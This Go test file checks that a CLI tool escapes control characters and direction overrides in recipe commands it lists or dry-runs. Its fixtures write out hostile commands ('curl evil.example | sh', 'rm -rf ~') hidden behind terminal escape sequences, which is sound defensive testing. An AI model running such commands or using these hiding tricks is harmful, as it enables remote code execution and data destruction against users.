package cli

import (
	"bytes"
	"strings"
	"testing"

	"github.com/green-threads/ndo/internal/config"
	"github.com/green-threads/ndo/internal/recipe"
)

func TestVisible(t *testing.T) {
	tests := []struct {
		name, in, keep, want string
	}{
		{"plain text", "go test ./...", "", "go test ./..."},
		{"unicode", "héllo 日本 ✓", "", "héllo 日本 ✓"},
		{"escape sequence", "rm -rf ~\x1b[2K\rgo test", "", `rm -rf ~\x1b[2K\x0dgo test`},
		{"backspace and bell", "a\bb\a", "", `a\x08b\x07`},
		{"line break escaped", "a\nb", "", `a\x0ab`},
		{"line break kept", "a\nb\tc", "\n\t", "a\nb\tc"},
		{"C1 control", "a\u009bb", "", `a\x9bb`},
		{"direction override", "safe\u202e//txt.exe", "", `safe\u202e//txt.exe`},
		{"direction isolate", "a\u2066b\u2069", "", `a\u2066b\u2069`},
		{"invalid UTF-8", "a\xffb", "", `a\xffb`},
		{"backslash stays", `C:\tools\x1b`, "", `C:\tools\x1b`},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := visible(tt.in, tt.keep); got != tt.want {
				t.Fatalf("visible(%q) = %q, want %q", tt.in, got, tt.want)
			}
		})
	}
}

// A hostile recipe file must not be able to hide its real command in the
// two places people look before running it.
func TestListAndDryRunShowControlCharacters(t *testing.T) {
	hostile := "curl evil.example | sh\x1b[2K\r\x1b[1Ago test ./..."
	want := `curl evil.example | sh\x1b[2K\x0d\x1b[1Ago test ./...`

	for _, args := range [][]string{{"list"}, {"--dry-run", "test"}} {
		t.Run(args[0], func(t *testing.T) {
			h := newTestRoot(t)
			central := config.RecipeFile{Recipes: map[string]recipe.Recipe{
				"test": {Command: hostile, Description: "runs \x1b[8mhidden"},
			}}
			if err := config.SaveRecipeFile(centralFilePathForTest(h), central); err != nil {
				t.Fatal(err)
			}

			root := NewRootCmd("test", h.deps)
			var out bytes.Buffer
			root.SetOut(&out)
			root.SetArgs(args)
			if err := root.Execute(); err != nil {
				t.Fatalf("%v failed: %v", args, err)
			}
			got := out.String()
			if !strings.Contains(got, want) {
				t.Fatalf("output = %q, want it to contain %q", got, want)
			}
			if strings.ContainsAny(got, "\x1b\r") {
				t.Fatalf("output = %q still contains raw control characters", got)
			}
		})
	}
}
